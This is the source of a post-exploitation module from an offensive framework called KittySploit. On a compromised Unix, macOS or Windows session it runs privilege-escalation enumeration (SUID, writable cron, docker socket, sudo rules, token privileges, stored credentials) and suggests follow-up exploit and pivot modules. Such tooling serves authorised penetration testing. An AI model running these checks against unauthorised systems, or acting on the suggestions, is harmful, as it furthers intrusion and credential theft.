from kittysploit import *
from lib.post.shell.platform_detect import detect_shell_platform


class Module(Post):
    __info__ = {
        "name": "Privesc Suggester",
        "description": "Combine shell capability profiling with local privilege escalation hints",
        "platform": Platform.MULTI,
        "author": "KittySploit Team",
        "session_type": [
            SessionType.SHELL,
            SessionType.METERPRETER,
            SessionType.SSH,
            SessionType.PHP,
            SessionType.PYTHON,
            SessionType.WINRM,
        ],
        "agent": {
            "risk": "intrusive",
            "effects": ["active_exploitation"],
            "expected_requests": 6,
            "reversible": False,
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "consumes_capabilities": ["shell"],
                "produces_capabilities": ["root"],
                "suggested_followups": [
                    "post/shell/linux/manage/kernel_lpe_2026_router",
                    "post/shell/linux/gather/suid_sgid_hunt",
                    "post/shell/multi/manage/pivot_autoroute",
                ],
            },
        },
    }

    target = OptChoice(
        "auto",
        "Target platform: auto, unix, windows, macos",
        False,
        choices=["auto", "unix", "windows", "macos"],
    )
    include_sudo = OptBool(True, "Include sudo -n -l on Unix targets", False)
    include_services = OptBool(True, "Include Windows service misconfig hints", False)

    UNIX_CHECKS = (
        ("identity", "id 2>/dev/null; groups 2>/dev/null"),
        ("kernel", "uname -sr 2>/dev/null"),
        ("capabilities", "command -v getcap >/dev/null 2>&1 && getcap -r / 2>/dev/null | head -n 40"),
        ("suid sample", "find / -xdev -perm -4000 -type f 2>/dev/null | head -n 40"),
        ("writable paths", "find /etc /usr/local/bin /usr/lib /opt -writable -type f 2>/dev/null | head -n 30"),
        ("cron writable", "find /etc/cron* /var/spool/cron -writable 2>/dev/null | head -n 20"),
        ("docker group", "getent group docker 2>/dev/null; test -S /var/run/docker.sock && ls -l /var/run/docker.sock"),
        ("interpreters", "for c in python3 python perl ruby gcc make nmap vim find awk sed; do command -v $c 2>/dev/null; done"),
    )

    MACOS_CHECKS = (
        ("identity", "id; groups"),
        ("admin", "dscl . -read Groups/admin GroupMembership 2>/dev/null"),
        ("sudo", "sudo -n -l 2>/dev/null"),
        ("csrutil", "csrutil status 2>/dev/null"),
        ("tcc", "tccutil list 2>/dev/null | head -n 25"),
        ("writable", "find /etc /tmp /var/tmp -writable -type f 2>/dev/null | head -n 25"),
        ("launchd user", "ls \"$HOME/Library/LaunchAgents\" 2>/dev/null"),
    )

    WINDOWS_CHECKS = (
        ("identity", "whoami /all"),
        ("privileges", "whoami /priv"),
        ("groups", "whoami /groups"),
        ("always install", "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul & reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul"),
        ("unquoted services", 'wmic service get name,pathname,startmode 2>nul | findstr /i /v "C:\\Windows"'),
        ("autologon", "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v DefaultUserName 2>nul"),
        ("stored creds", "cmdkey /list 2>nul"),
    )

    def run(self):
        platform = self._detect_platform()
        print_info("=" * 80)
        print_status("Privesc suggester")
        print_info(f"Platform: {platform}")

        if platform == "windows":
            checks = self.WINDOWS_CHECKS
        elif platform == "macos":
            checks = self.MACOS_CHECKS
        else:
            checks = self.UNIX_CHECKS
        collected = {}
        for label, command in checks:
            if label == "capabilities" and platform == "unix" and not self._cmd("command -v getcap >/dev/null 2>&1 && echo yes"):
                continue
            output = self._cmd(command)
            collected[label] = output
            self._print_block(label, output)

        if platform in ("unix", "macos") and self.include_sudo:
            sudo_out = self._cmd("sudo -n -l 2>/dev/null")
            collected["sudo"] = sudo_out
            self._print_block("sudo -l", sudo_out)

        suggestions = self._suggest(platform, collected)
        print_info("-" * 80)
        print_status("Suggested privesc paths")
        if not suggestions:
            print_info("  (no high-confidence paths detected — review raw output above)")
        else:
            for item in suggestions:
                severity = item.get("severity", "info").upper()
                print_info(f"  [{severity}] {item['title']}")
                print_info(f"           {item['detail']}")

        print_info("=" * 80)
        print_success("Privesc suggestion pass completed")
        return True

    def _cmd(self, command: str) -> str:
        try:
            output = self.cmd_execute(command)
            return output.strip() if output else ""
        except Exception as exc:
            return f"(failed: {exc})"

    def _detect_platform(self) -> str:
        return detect_shell_platform(self._cmd, str(self.target or "auto"))

    def _print_block(self, label: str, output: str):
        print_info("-" * 80)
        print_status(label)
        if output:
            for line in output.splitlines()[:35]:
                print_info(f"  {line}")
        else:
            print_info("  (no output)")

    def _suggest(self, platform: str, data: dict) -> list:
        joined = "\n".join(data.values()).lower()
        out = []

        if platform == "macos":
            if " admin " in joined or "admin" in data.get("admin", "").lower():
                out.append({"severity": "medium", "title": "Admin group membership", "detail": "Review dscl admin members for privileged tooling."})
            if "sip enabled" in joined or "system integrity protection" in joined:
                out.append({"severity": "info", "title": "SIP enabled", "detail": "Many kernel / filesystem tampering paths are restricted."})
            if data.get("launchd user"):
                out.append({"severity": "medium", "title": "User LaunchAgents", "detail": "post/shell/macos/gather/launch_agents_audit"})
            if data.get("tcc"):
                out.append({"severity": "low", "title": "TCC entries visible", "detail": "post/shell/macos/gather/tcc_services_list"})
            if "nopasswd" in joined:
                out.append({"severity": "high", "title": "passwordless sudo", "detail": "sudo -l shows NOPASSWD rules."})
        elif platform == "unix":
            if "uid=0" in joined or "root" in data.get("identity", "").splitlines()[0].lower():
                out.append({"severity": "info", "title": "Already root", "detail": "Current identity appears privileged."})
            if "(root)" in data.get("sudo", "").lower() or "nopasswd" in joined:
                out.append({"severity": "high", "title": "Sudo misconfiguration", "detail": "Review sudo -l output for NOPASSWD or broad command allowances."})
            if "/docker.sock" in joined or "docker:" in joined:
                out.append({"severity": "high", "title": "Docker socket / group access", "detail": "Docker membership or socket access may allow host escape / root."})
            if data.get("capabilities"):
                out.append({"severity": "medium", "title": "File capabilities present", "detail": "Inspect getcap output for cap_setuid, cap_sys_admin, cap_dac_override."})
            if data.get("suid sample"):
                out.append({"severity": "medium", "title": "SUID binaries found", "detail": "Run post/shell/linux/gather/suid_sgid_hunt for GTFOBins matching."})
            if data.get("cron writable"):
                out.append({"severity": "high", "title": "Writable cron paths", "detail": "Writable cron directories or scripts can lead to root execution."})
            if any(x in joined for x in ("python3", "python", "gcc", "make")):
                out.append({"severity": "low", "title": "Build/runtime tooling available", "detail": "Compilers or interpreters may support custom exploit staging."})
            if "nt authority\\system" not in joined and "uid=0" not in joined:
                if "4.4" in data.get("kernel", "") or "5." in data.get("kernel", "") or "6." in data.get("kernel", ""):
                    out.append(
                        {
                            "severity": "medium",
                            "title": "Kernel LPE router (2026)",
                            "detail": "Run post/shell/linux/manage/kernel_lpe_2026_router (auto_run=false to rank, then auto_run=true).",
                        }
                    )
        else:
            privs = data.get("privileges", "").lower()
            if "impersonate" in privs or "assignprimarytoken" in privs:
                out.append({"severity": "high", "title": "Token impersonation privileges", "detail": "SeImpersonate/SeAssignPrimaryToken — try post/shell/windows/manage/token_impersonation."})
            if "debug" in privs:
                out.append({"severity": "medium", "title": "SeDebugPrivilege", "detail": "Process memory access may enable credential or token theft."})
            if "alwaysinstallElevated" in joined.replace(" ", "") or "0x1" in data.get("always install", ""):
                out.append({"severity": "high", "title": "AlwaysInstallElevated", "detail": "MSI packages may install with elevated privileges."})
            if self.include_services and data.get("unquoted services"):
                bad = [line for line in data["unquoted services"].splitlines() if " " in line and ".exe" in line.lower()]
                if bad:
                    out.append({"severity": "medium", "title": "Unquoted service paths", "detail": "Services with spaces in unquoted paths may be hijackable."})
            if "mandatory label\\high mandatory level" in joined:
                out.append({"severity": "info", "title": "High integrity session", "detail": "Already elevated relative to medium integrity users."})
            elif "mandatory label\\medium mandatory level" in joined:
                out.append({"severity": "low", "title": "Medium integrity", "detail": "Review UAC bypass modules if admin membership is present."})
            if data.get("stored creds") and "target=" in joined:
                out.append({"severity": "medium", "title": "Stored credentials", "detail": "cmdkey entries may be reusable for lateral movement."})

        if "no tty" in joined or "restricted" in joined:
            out.append({"severity": "low", "title": "Constrained shell", "detail": "Review post/shell/multi/gather/restricted_shell_audit and shell_capability_profiler."})

        return out
